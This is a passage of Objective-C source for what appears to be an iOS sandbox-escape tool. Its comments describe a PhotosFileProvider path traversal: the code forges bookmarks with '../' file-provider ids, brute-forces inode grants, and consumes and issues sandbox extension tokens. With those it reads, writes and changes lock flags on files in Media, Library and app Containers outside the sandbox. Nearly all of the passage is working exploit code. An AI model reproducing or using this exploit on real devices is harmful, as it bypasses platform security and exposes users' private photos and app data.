            anchorInode = number.unsignedLongLongValue;
            anchorIndex = (NSUInteger)i;
            break;
        }
    }

    // Bootstrap from the data-volume home if the scan named no ancestor: grant
    // each low inode and keep the one the daemon resolves to the home path.
    if (!anchor) {
        for (NSString *boot in @[@"/private/var/mobile", @"/private/var"]) {
            if (![path hasPrefix:boot]) continue;
            for (unsigned long long inode = 1; inode <= 512; inode++) {
                NSDictionary *grant = GrantFid(inode);
                if ([grant[@"ok"] boolValue] && [grant[@"path"] isEqualToString:boot]) {
                    anchor = boot;
                    anchorInode = inode;
                    anchorIndex = boot.pathComponents.count;
                    break;
                }
            }
            if (anchor) break;
        }
    }
    if (!anchor) return 0;

    unsigned long long currentInode = anchorInode;
    NSString *currentPath = anchor;
    for (NSUInteger i = anchorIndex; i < components.count; i++) {
        NSString *wanted = components[i];
        NSDictionary *grant = GrantFid(currentInode);
        if (![grant[@"ok"] boolValue]) return 0;
        DIR *directory = opendir(currentPath.fileSystemRepresentation);
        if (!directory) return 0;
        unsigned long long nextInode = 0;
        struct dirent *entry;
        while ((entry = readdir(directory))) {
            if (!strcmp(entry->d_name, wanted.fileSystemRepresentation)) {
                nextInode = entry->d_ino;
                break;
            }
        }
        closedir(directory);
        if (!nextInode) return 0;
        currentInode = nextInode;
        currentPath = [currentPath stringByAppendingPathComponent:wanted];
    }
    return currentInode;
}

NSDictionary *hd_fid_grant(NSString *path) {
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (BlobswapGrant(canonical)) {
        return @{ @"ok": @YES, @"stage": @"done", @"path": canonical,
                  @"backend": @"blobswap" };
    }

    unsigned long long inode = 0;
    struct stat status;
    if (lstat(path.fileSystemRepresentation, &status) == 0) {
        inode = status.st_ino;
    } else {
        NSNumber *known = BuildInoMap()[path];
        if (known) inode = known.unsignedLongLongValue;
    }
    if (!inode) inode = ResolveInodeByWalk(path);
    if (!inode) {
        return @{ @"ok": @NO, @"stage": @"inode",
                  @"detail": @"could not resolve the directory inode" };
    }
    return GrantFid(inode);
}

/// PhotosFileProvider path traversal. The daemon resolves the forged fpid out
/// of its own tree and returns a scope token for the target path, which is what
/// lets the process reach Containers/Media/Library without a sandbox exception.
NSDictionary *hd_photos_grant(NSString *path) {
    NSString *mediaRoot = @"/private/var/mobile/Media";
    NSString *libraryRoot = @"/private/var/mobile/Library";
    NSString *containersRoot = @"/private/var/mobile/Containers";
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (!canonical.length) {
        return @{ @"ok": @NO, @"stage": @"path", @"detail": @"empty path" };
    }
    if (BlobswapGrant(canonical)) {
        return @{ @"ok": @YES, @"stage": @"done", @"path": canonical,
                  @"backend": @"blobswap" };
    }
    NSDictionary *connection = hd_connect();
    if (![connection[@"ok"] boolValue]) return connection;
    if (ConnectionLost()) {
        return @{ @"ok": @NO, @"stage": @"interrupted",
                  @"detail": @"the XPC connection was interrupted" };
    }

    NSString *relative = nil;
    if ([canonical isEqualToString:mediaRoot] ||
        [canonical hasPrefix:[mediaRoot stringByAppendingString:@"/"]]) {
        relative = @"../../../../../Media";
        if (canonical.length > mediaRoot.length)
            relative = [relative stringByAppendingString:[canonical substringFromIndex:mediaRoot.length]];
    } else if ([canonical isEqualToString:libraryRoot] ||
               [canonical hasPrefix:[libraryRoot stringByAppendingString:@"/"]]) {
        relative = @"../../../../../Library";
        if (canonical.length > libraryRoot.length)
            relative = [relative stringByAppendingString:[canonical substringFromIndex:libraryRoot.length]];
    } else if ([canonical hasPrefix:[containersRoot stringByAppendingString:@"/"]]) {
        relative = [@"../../../../" stringByAppendingString:
                    [canonical substringFromIndex:containersRoot.length + 1]];
    } else {
        return @{ @"ok": @NO, @"stage": @"path",
                  @"detail": @"path must be under Media, Library or Containers" };
    }

    NSData *carrier = nil;
    NSString *blob = nil;
    NSString *domain = nil;
    if (!FPCarrier(&carrier, &blob, &domain)) {
        return @{ @"ok": @NO, @"stage": @"carrier",
                  @"detail": @"could not build the carrier bookmark" };
    }
    NSString *fpid = FPIDMake(blob, @"com.apple.mobileslideshow.PhotosFileProvider", @"", relative);
    NSString *forgeError = nil;
    NSData *forged = RebuildWithKey(carrier, 0x2070,
                                    [fpid dataUsingEncoding:NSUTF8StringEncoding],
                                    0x0101, NO, &forgeError);
    if (!forged) {
        return @{ @"ok": @NO, @"stage": @"forge",
                  @"detail": forgeError ?: @"could not forge the bookmark" };
    }

    NSString *url = nil;
    NSString *error = nil;
    NSData *scope = nil;
    if (!ResolveOnceTimeout(forged, &url, &scope, &error, 8)) {
        if (ConnectionLost()) {
            return @{ @"ok": @NO, @"stage": @"interrupted",
                      @"detail": @"the XPC connection was interrupted" };
        }
        return @{ @"ok": @NO, @"stage": @"resolve",
                  @"detail": error.length ? error : @"no scope token in the reply" };
    }
    int64_t handle = ConsumeScope(scope);
    if (handle < 0) {
        return @{ @"ok": @NO, @"stage": @"consume",
                  @"detail": @"the sandbox extension could not be consumed" };
    }
    const char *target = canonical.fileSystemRepresentation;
    if (!target || access(target, R_OK) != 0) {
        return @{ @"ok": @NO, @"stage": @"verify",
                  @"detail": [NSString stringWithFormat:@"granted scope does not cover %@", canonical] };
    }
    NSString *resolved = NormalizedPrivatePath([url stringByStandardizingPath]);
    L(@"grant(photos %@): %@ (handle %lld, token %@)", relative,
      resolved.length ? resolved : canonical, handle, TokenClass(scope));
    return @{ @"ok": @YES, @"stage": @"done",
              @"path": resolved.length ? resolved : canonical,
              @"handle": @(handle),
              @"tokenClass": TokenClass(scope) };
}

static NSDictionary *hd_bookmark_grant(NSString *path) {
    struct stat status;
    if (lstat(path.fileSystemRepresentation, &status) != 0) {
        int code = errno;
        return @{ @"ok": @NO, @"stage": @"lstat", @"errnoValue": @(code),
                  @"detail": ErrnoDetail(code) };
    }
    NSString *bookmarkError = nil;
    NSData *bookmark = BookmarkFor(path, &bookmarkError);
    if (!bookmark.length) {
        return @{ @"ok": @NO, @"stage": @"bookmark",
                  @"detail": bookmarkError ?: @"could not create a bookmark" };
    }
    NSString *url = nil;
    NSString *error = nil;
    NSData *scope = nil;
    if (!ResolveOnceTimeout(bookmark, &url, &scope, &error, 8)) {
        if (ConnectionLost()) {
            return @{ @"ok": @NO, @"stage": @"interrupted",
                      @"detail": @"the XPC connection was interrupted" };
        }
        return @{ @"ok": @NO, @"stage": @"resolve",
                  @"detail": error ?: @"no scope token in the reply" };
    }
    int64_t handle = ConsumeScope(scope);
    if (handle < 0) {
        return @{ @"ok": @NO, @"stage": @"consume",
                  @"detail": @"the sandbox extension could not be consumed" };
    }
    NSString *resolved = NormalizedPrivatePath(url);
    L(@"grant(bookmark): %@ -> %@ (handle %lld)", path,
      resolved.length ? resolved : @"?", handle);
    return @{ @"ok": @YES, @"stage": @"done",
              @"path": resolved.length ? resolved : path,
              @"handle": @(handle) };
}

NSDictionary *hd_grant_path(NSString *path) {
    if (!path.length) {
        return @{ @"ok": @NO, @"stage": @"path", @"detail": @"empty path" };
    }

    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    L(@"grant: %@", canonical);

    // blobswap is the default escape. Only a failure hands the target to
    // hotd0g, whose own carrier and inode walk are the fallback.
    if (BlobswapGrant(canonical)) {
        return @{ @"ok": @YES, @"stage": @"done", @"path": canonical,
                  @"backend": @"blobswap" };
    }

    // Reuses a live connection and reconnects after an interruption.
    NSDictionary *connection = hd_connect();
    if (![connection[@"ok"] boolValue]) return connection;
    if (ConnectionLost()) {
        return @{ @"ok": @NO, @"stage": @"interrupted",
                  @"detail": @"the XPC connection was interrupted" };
    }

    if ([canonical isEqualToString:@"/private/var/mobile/Library"] ||
        [canonical hasPrefix:@"/private/var/mobile/Library/"]) {
        NSDictionary *grant = hd_fid_grant(canonical);
        // FileProvider refuses hidden items such as .facet-backups (EPERM);
        // the Library token covers every descendant, so fall back to it.
        if (![grant[@"ok"] boolValue] && !ConnectionLost() &&
            ![canonical isEqualToString:@"/private/var/mobile/Library"]) {
            L(@"grant %@ failed (%@), falling back to Library", canonical, grant[@"detail"]);
            grant = hd_fid_grant(@"/private/var/mobile/Library");
        }
        return grant;
    }
    if ([canonical isEqualToString:@"/private/var/mobile/Media"] ||
        [canonical hasPrefix:@"/private/var/mobile/Media/"] ||
        [canonical hasPrefix:@"/private/var/mobile/Containers/"]) {
        NSDictionary *grant = hd_photos_grant(canonical);
        if ([grant[@"ok"] boolValue]) return grant;
        L(@"grant %@ via Photos failed (%@), falling back to bookmark",
          canonical, grant[@"detail"] ?: @"?");
    }
    return hd_bookmark_grant(canonical);
}

#pragma mark - grant cache

static NSMutableSet<NSString *> *gGranted = nil;

static NSLock *GrantedLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static BOOL IsGranted(NSString *directory) {
    NSLock *lock = GrantedLock();
    [lock lock];
    if (!gGranted) gGranted = [NSMutableSet set];
    BOOL granted = [gGranted containsObject:directory];
    [lock unlock];
    return granted;
}

static void MarkGranted(NSString *directory, BOOL granted) {
    NSLock *lock = GrantedLock();
    [lock lock];
    if (!gGranted) gGranted = [NSMutableSet set];
    if (granted) [gGranted addObject:directory];
    else [gGranted removeObject:directory];
    [lock unlock];
}

static NSDictionary *EnsureGranted(NSString *directory) {
    if (IsGranted(directory)) {
        return @{ @"ok": @YES, @"stage": @"done", @"detail": @"already granted" };
    }
    NSDictionary *grant = hd_grant_path(directory);
    if ([grant[@"ok"] boolValue]) MarkGranted(directory, YES);
    return grant;
}

static NSDictionary *GrantFailure(NSDictionary *grant) {
    return @{ @"ok": @NO, @"stage": @"grant",
              @"grantStage": grant[@"stage"] ?: @"",
              @"detail": grant[@"detail"] ?: @"access was not granted" };
}

#pragma mark - file access

NSDictionary *hd_read_file(NSString *path) {
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (!canonical.length) {
        return @{ @"ok": @NO, @"stage": @"path", @"detail": @"empty path" };
    }
    NSString *directory = [canonical stringByDeletingLastPathComponent];
    NSDictionary *grant = EnsureGranted(directory);
    if (![grant[@"ok"] boolValue]) return GrantFailure(grant);

    const char *filePath = canonical.fileSystemRepresentation;
    int fd = filePath ? open(filePath, O_RDONLY) : -1;
    if (fd < 0 && (errno == EACCES || errno == EPERM)) {
        MarkGranted(directory, NO);
        grant = EnsureGranted(directory);
        if ([grant[@"ok"] boolValue]) {
            fd = filePath ? open(filePath, O_RDONLY) : -1;
        }
    }
    if (fd < 0) {
        int code = filePath ? errno : EINVAL;
        return @{ @"ok": @NO, @"stage": @"open", @"errnoValue": @(code),
                  @"detail": ErrnoDetail(code) };
    }

    NSMutableData *data = [NSMutableData data];
    uint8_t buffer[65536];
    for (;;) {
        ssize_t count = read(fd, buffer, sizeof(buffer));
        if (count < 0) {
            int code = errno;
            close(fd);
            return @{ @"ok": @NO, @"stage": @"read", @"errnoValue": @(code),
                      @"detail": ErrnoDetail(code) };
        }
        if (count == 0) break;
        [data appendBytes:buffer length:(NSUInteger)count];
    }
    close(fd);
    L(@"read %@: %lu bytes", canonical, (unsigned long)data.length);
    return @{ @"ok": @YES, @"stage": @"done", @"data": data };
}

NSDictionary *hd_write_file(NSString *path, NSData *data) {
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (!canonical.length || !data) {
        return @{ @"ok": @NO, @"stage": @"path", @"detail": @"invalid argument" };
    }
    NSString *directory = [canonical stringByDeletingLastPathComponent];
    NSDictionary *grant = EnsureGranted(directory);
    if (![grant[@"ok"] boolValue]) return GrantFailure(grant);

    const char *filePath = canonical.fileSystemRepresentation;
    int fd = filePath ? open(filePath, O_WRONLY | O_TRUNC) : -1;
    if (fd < 0 && (errno == EACCES || errno == EPERM)) {
        MarkGranted(directory, NO);
        grant = EnsureGranted(directory);
        if ([grant[@"ok"] boolValue]) {
            fd = filePath ? open(filePath, O_WRONLY | O_TRUNC) : -1;
        }
    }
    if (fd < 0) {
        int code = filePath ? errno : EINVAL;
        return @{ @"ok": @NO, @"stage": @"open", @"errnoValue": @(code),
                  @"detail": ErrnoDetail(code) };
    }

    const uint8_t *bytes = data.bytes;
    NSUInteger remaining = data.length;
    while (remaining > 0) {
        ssize_t count = write(fd, bytes, remaining);
        if (count <= 0) {
            int code = (count < 0) ? errno : EIO;
            close(fd);
            return @{ @"ok": @NO, @"stage": @"write", @"errnoValue": @(code),
                      @"detail": ErrnoDetail(code) };
        }
        bytes += count;
        remaining -= (NSUInteger)count;
    }
    fsync(fd);
    close(fd);
    L(@"write %@: %lu bytes", canonical, (unsigned long)data.length);
    return @{ @"ok": @YES, @"stage": @"done" };
}

#pragma mark - file lock

NSDictionary *hd_file_flags(NSString *path) {
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (!canonical.length) {
        return @{ @"ok": @NO, @"stage": @"path", @"detail": @"empty path" };
    }
    NSString *directory = [canonical stringByDeletingLastPathComponent];
    NSDictionary *grant = EnsureGranted(directory);
    if (![grant[@"ok"] boolValue]) return GrantFailure(grant);

    const char *filePath = canonical.fileSystemRepresentation;
    struct stat info;
    int rc = filePath ? lstat(filePath, &info) : -1;
    if (rc != 0 && (errno == EACCES || errno == EPERM)) {
        MarkGranted(directory, NO);
        grant = EnsureGranted(directory);
        if ([grant[@"ok"] boolValue]) {
            rc = filePath ? lstat(filePath, &info) : -1;
        }
    }
    if (rc != 0) {
        int code = filePath ? errno : EINVAL;
        return @{ @"ok": @NO, @"stage": @"lstat", @"errnoValue": @(code),
                  @"detail": ErrnoDetail(code) };
    }

    BOOL locked = (info.st_flags & UF_IMMUTABLE) != 0;
    return @{ @"ok": @YES, @"stage": @"done", @"flags": @(info.st_flags),
              @"locked": @(locked) };
}

NSDictionary *hd_set_file_locked(NSString *path, BOOL locked) {
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (!canonical.length) {
        return @{ @"ok": @NO, @"stage": @"path", @"detail": @"empty path" };
    }
    NSString *directory = [canonical stringByDeletingLastPathComponent];
    NSDictionary *grant = EnsureGranted(directory);
    if (![grant[@"ok"] boolValue]) return GrantFailure(grant);

    const char *filePath = canonical.fileSystemRepresentation;
    struct stat info;
    int rc = filePath ? lstat(filePath, &info) : -1;
    if (rc != 0 && (errno == EACCES || errno == EPERM)) {
        MarkGranted(directory, NO);
        grant = EnsureGranted(directory);
        if ([grant[@"ok"] boolValue]) {
            rc = filePath ? lstat(filePath, &info) : -1;
        }
    }
    if (rc != 0) {
        int code = filePath ? errno : EINVAL;
        return @{ @"ok": @NO, @"stage": @"lstat", @"errnoValue": @(code),
                  @"detail": ErrnoDetail(code) };
    }

    // Only the user-immutable flag is touched; every other flag keeps its value.
    u_long wanted = locked ? (info.st_flags | UF_IMMUTABLE)
                           : (info.st_flags & ~(u_long)UF_IMMUTABLE);
    if (wanted == info.st_flags) {
        return @{ @"ok": @YES, @"stage": @"done", @"locked": @(locked),
                  @"detail": locked ? @"already locked" : @"already unlocked" };
    }

    rc = filePath ? chflags(filePath, wanted) : -1;
    if (rc != 0 && (errno == EACCES || errno == EPERM)) {
        // A stale access grant also shows up as EPERM, so renew it once.
        MarkGranted(directory, NO);
        grant = EnsureGranted(directory);
        if ([grant[@"ok"] boolValue]) {
            rc = filePath ? chflags(filePath, wanted) : -1;
        }
    }
    if (rc != 0) {
        int code = filePath ? errno : EINVAL;
        L(@"chflags %@ failed: %@", canonical, ErrnoDetail(code));
        return @{ @"ok": @NO, @"stage": @"chflags", @"errnoValue": @(code),
                  @"detail": ErrnoDetail(code) };
    }

    struct stat check;
    if (!filePath || lstat(filePath, &check) != 0) {
        int code = filePath ? errno : EINVAL;
        return @{ @"ok": @NO, @"stage": @"lstat", @"errnoValue": @(code),
                  @"detail": ErrnoDetail(code) };
    }
    BOOL nowLocked = (check.st_flags & UF_IMMUTABLE) != 0;
    L(@"chflags %@: locked=%d (flags 0x%lx -> 0x%lx)", canonical, nowLocked,
      (unsigned long)info.st_flags, (unsigned long)check.st_flags);
    if (nowLocked != locked) {
        return @{ @"ok": @NO, @"stage": @"verify", @"locked": @(nowLocked),
                  @"detail": locked ? @"the immutable flag was not kept"
                                    : @"the immutable flag could not be cleared" };
    }
    return @{ @"ok": @YES, @"stage": @"done", @"locked": @(nowLocked) };
}

int64_t hd_consume_token(NSString *token) {
    if (!token.length) return -1;
    const char *utf8 = token.UTF8String;
    if (!utf8 || utf8[0] == '\0') return -1;
    int64_t handle = sandbox_extension_consume(utf8);
    if (handle >= 0) {
        L(@"consume_token: ok (handle %lld)", handle);
    } else {
        L(@"consume_token: failed (errno=%d)", errno);
    }
    return handle;
}

NSString *hd_issue_token(NSString *path) {
    if (!path.length) return nil;
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (!canonical.length) return nil;
    const char *filePath = canonical.fileSystemRepresentation;
    char *issued = filePath
        ? sandbox_extension_issue_file("com.apple.app-sandbox.read-write", filePath, 0)
        : NULL;
    if (!issued) {
        L(@"issue_token(%@): failed (errno=%d)", canonical, errno);
        return nil;
    }
    NSString *token = [NSString stringWithUTF8String:issued];
    free(issued);
    if (!token.length) {
        L(@"issue_token(%@): empty token", canonical);
        return nil;
    }
    L(@"issue_token(%@): ok (%lu chars)", canonical, (unsigned long)token.length);
    return token;
}

#pragma mark - read-only filesystem primitives

static NSString *ModeString(mode_t m) {
    char s[11];
    switch (m & S_IFMT) {
        case S_IFDIR:  s[0] = 'd'; break;
        case S_IFLNK:  s[0] = 'l'; break;
        case S_IFREG:  s[0] = '-'; break;
        case S_IFSOCK: s[0] = 's'; break;
        case S_IFIFO:  s[0] = 'p'; break;
        case S_IFCHR:  s[0] = 'c'; break;
        case S_IFBLK:  s[0] = 'b'; break;
        default:       s[0] = '?'; break;
    }
    const char *rwx = "rwxrwxrwx";
    for (int i = 0; i < 9; i++) s[i + 1] = (m & (1 << (8 - i))) ? rwx[i] : '-';
    if (m & S_ISUID) s[3] = (m & S_IXUSR) ? 's' : 'S';
    if (m & S_ISGID) s[6] = (m & S_IXGRP) ? 's' : 'S';
    if (m & S_ISVTX) s[9] = (m & S_IXOTH) ? 't' : 'T';
    s[10] = 0;
    return @(s);
}

/// Counts entries without keeping them. -1 means opendir failed; errno is left set.
static int CountEntries(const char *p) {
    DIR *d = opendir(p);
    if (!d) return -1;
    int n = 0;
    struct dirent *e;
    while ((e = readdir(d))) {
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        n++;
    }
    closedir(d);
    return n;
}

/// Used by hd_status; `count` adds the opendir walk.
static NSDictionary *StatusCommon(NSString *path, BOOL count) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return @{ @"exists": @NO, @"errnoValue": @(EINVAL), @"isDir": @NO,
                      @"readable": @NO, @"writable": @NO, @"listable": @NO,
                      @"entryCount": @(-1) };
    struct stat st;
    BOOL exists = (lstat(p, &st) == 0);
    int le = exists ? 0 : errno;
    BOOL isDir = NO;
    if (exists) {
        isDir = S_ISDIR(st.st_mode);
        if (S_ISLNK(st.st_mode)) {
            struct stat ts;
            if (stat(p, &ts) == 0) isDir = S_ISDIR(ts.st_mode);
        }
    }
    BOOL readable = (access(p, R_OK) == 0);
    BOOL writable = (access(p, W_OK) == 0);   // permission query only; writes nothing
    int n = count && isDir ? CountEntries(p) : -1;
    return @{ @"exists": @(exists), @"errnoValue": @(le), @"isDir": @(isDir),
              @"readable": @(readable), @"writable": @(writable),
              @"listable": @(count ? (n >= 0) : (readable && isDir)),
              @"entryCount": @(n),
              @"size": @(exists ? (unsigned long long)st.st_size : 0),
              @"modeString": exists ? ModeString(st.st_mode) : @"?????????",
              @"uid": @(exists ? st.st_uid : 0),
              @"gid": @(exists ? st.st_gid : 0),
              @"mtime": @(exists ? (double)st.st_mtimespec.tv_sec : 0) };
}

NSDictionary *hd_status(NSString *path) { return StatusCommon(path, YES); }

NSDictionary *hd_list(NSString *path) {
    const char *p = path.fileSystemRepresentation;
    DIR *d = p ? opendir(p) : NULL;
    if (!d) {
        int e = p ? errno : EINVAL;
        return @{ @"ok": @NO, @"errnoValue": @(e), @"entries": @[] };
    }
    NSMutableArray *out = [NSMutableArray array];
    struct dirent *e;
    int readError = 0;
    NSUInteger skippedNames = 0;
    for (;;) {
        errno = 0;
        e = readdir(d);
        if (!e) {
            readError = errno;
            break;
        }
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        NSString *name = @(e->d_name);
        if (!name) {
            skippedNames++;
            continue;
        }
        NSString *full = [path isEqualToString:@"/"]
            ? [@"/" stringByAppendingString:name]
            : [path stringByAppendingPathComponent:name];
        const char *fp = full.fileSystemRepresentation;

        struct stat st;
        BOOL haveStat = (fp && lstat(fp, &st) == 0);
        BOOL isLink = haveStat && S_ISLNK(st.st_mode);
        BOOL isDir  = haveStat && S_ISDIR(st.st_mode);
        NSString *linkTarget = nil;
        BOOL linkIsDir = NO;
        if (isLink) {
            char buf[PATH_MAX];
            ssize_t n = readlink(fp, buf, sizeof(buf) - 1);
            if (n > 0) { buf[n] = 0; linkTarget = @(buf); }
            struct stat ts;
            if (stat(fp, &ts) == 0) linkIsDir = S_ISDIR(ts.st_mode);
        }
        [out addObject:@{
            @"name": name,
            @"path": full,
            @"isDir": @(isDir),
            @"isLink": @(isLink),
            @"linkTarget": linkTarget ?: @"",
            @"linkIsDir": @(linkIsDir),
            @"size": @(haveStat ? (unsigned long long)st.st_size : 0),
            @"mode": @(haveStat ? st.st_mode : 0),
            @"modeString": haveStat ? ModeString(st.st_mode) : @"?????????",
            @"uid": @(haveStat ? st.st_uid : 0),
            @"gid": @(haveStat ? st.st_gid : 0),
            @"mtime": @(haveStat ? (double)st.st_mtimespec.tv_sec : 0),
            @"readable": @(fp && access(fp, R_OK) == 0),
            @"writable": @(fp && access(fp, W_OK) == 0),
            @"statted": @(haveStat),
        }];
    }
    closedir(d);
    if (readError)
        return @{ @"ok": @NO, @"complete": @NO, @"errnoValue": @(readError),
                  @"skippedNames": @(skippedNames), @"entries": out };
    [out sortUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
        BOOL da = [a[@"isDir"] boolValue] || [a[@"linkIsDir"] boolValue];
        BOOL db = [b[@"isDir"] boolValue] || [b[@"linkIsDir"] boolValue];
        if (da != db) return da ? NSOrderedAscending : NSOrderedDescending;
        return [a[@"name"] localizedStandardCompare:b[@"name"]];
    }];
    return @{ @"ok": @YES, @"complete": @(skippedNames == 0),
              @"skippedNames": @(skippedNames), @"errnoValue": @0, @"entries": out };
}

NSDictionary *hd_read(NSString *path, unsigned long long offset, unsigned long long maxBytes) {
    const char *p = path.fileSystemRepresentation;
    int fd = p ? open(p, O_RDONLY) : -1;
    if (fd < 0) return @{ @"ok": @NO, @"errnoValue": @(p ? errno : EINVAL), @"size": @0 };
    struct stat st;
    unsigned long long size = (fstat(fd, &st) == 0) ? (unsigned long long)st.st_size : 0;
    if (offset && lseek(fd, (off_t)offset, SEEK_SET) < 0) {
        int e = errno; close(fd);
        return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @(size) };
    }
    NSMutableData *buf = [NSMutableData dataWithLength:(NSUInteger)maxBytes];
    ssize_t got = read(fd, buf.mutableBytes, (size_t)maxBytes);
    int e = (got < 0) ? errno : 0;
    close(fd);
    if (got < 0) return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @(size) };
    [buf setLength:(NSUInteger)got];
    return @{ @"ok": @YES, @"errnoValue": @0, @"size": @(size), @"data": buf };
}

NSDictionary *hd_identity(void) {
    struct utsname u;
    uname(&u);
    NSOperatingSystemVersion v = [NSProcessInfo processInfo].operatingSystemVersion;
    NSString *build = @"";
    size_t len = 0;
    if (sysctlbyname("kern.osversion", NULL, &len, NULL, 0) == 0 && len) {
        char *b = malloc(len);
        if (b && sysctlbyname("kern.osversion", b, &len, NULL, 0) == 0) build = @(b);
        free(b);
    }
    return @{
        @"machine": @(u.machine),
        @"os": [NSString stringWithFormat:@"%ld.%ld.%ld", (long)v.majorVersion,
                (long)v.minorVersion, (long)v.patchVersion],
        @"build": build,
        @"bundleID": [NSBundle mainBundle].bundleIdentifier ?: @"",
        @"pid": @(getpid()),
        @"uid": @(getuid()),
    };
}

/// Legacy entry point: the old shim resolved a plain bookmark here. The
/// working route is `hd_grant_path`, which picks LocalStorage `fid=` for
/// Library paths and Photos traversal for Media/Containers.
NSDictionary *hd_grant(NSString *path) {
    return hd_grant_path(path);
}
